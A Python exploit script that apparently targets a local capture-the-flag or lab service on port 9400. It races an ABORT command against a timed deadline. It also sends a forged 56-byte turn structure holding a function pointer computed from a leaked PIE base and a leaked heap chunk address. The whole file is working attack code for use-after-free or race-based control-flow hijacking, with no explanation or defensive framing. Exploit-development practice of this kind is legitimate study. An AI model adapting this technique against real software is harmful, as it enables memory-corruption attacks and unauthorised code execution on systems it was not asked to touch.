#!/usr/bin/env python3
"""Race RED ABORT+NOTE56 with BLUE TURN using derived PIE and H3 pointers."""

import argparse
from pathlib import Path
import socket
import struct
import time

from sq7_keylock_turn import recv_reply, wait_for_deadline


def hex_pointer(value: str) -> int:
    pointer = int(value, 16)
    if pointer < 0 or pointer >= 1 << 64:
        raise argparse.ArgumentTypeError("pointer must fit in 64 bits")
    return pointer


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--pie", type=hex_pointer, required=True,
                        help="PIE base derived from NOTE48 leak")
    parser.add_argument("--h3", type=hex_pointer, required=True,
                        help="H3 heap chunk address derived from NOTE32 leak")
    parser.add_argument("--deadline-file", type=Path, required=True)
    parser.add_argument("--offset-ns", type=int, default=1_000_000)
    args = parser.parse_args()

    fake_turn = struct.pack(
        "<Q4sI16sQQQ",
        0x4B45594C4F434B32,
        b"BOTH",
        1,
        b"fake\0".ljust(16, b"\0"),
        args.pie + 0x40C9,
        0,
        args.h3,
    )
    assert len(fake_turn) == 56

    with socket.create_connection(("127.0.0.1", 9400), timeout=5) as conn:
        conn.settimeout(5)
        print("BANNER:", repr(conn.recv(4096)), flush=True)
        print(f"ARMED deadline_file={args.deadline_file}", flush=True)
        deadline = wait_for_deadline(args.deadline_file, args.offset_ns)
        actual = time.monotonic_ns()
        conn.sendall(b"ABORT\nNOTE " + fake_turn.hex().encode("ascii") + b"\n")
        print(f"SENT offset_ns={actual - deadline}", flush=True)
        print("RESPONSE:", repr(recv_reply(conn, 5.0)), flush=True)


if __name__ == "__main__":
    main()
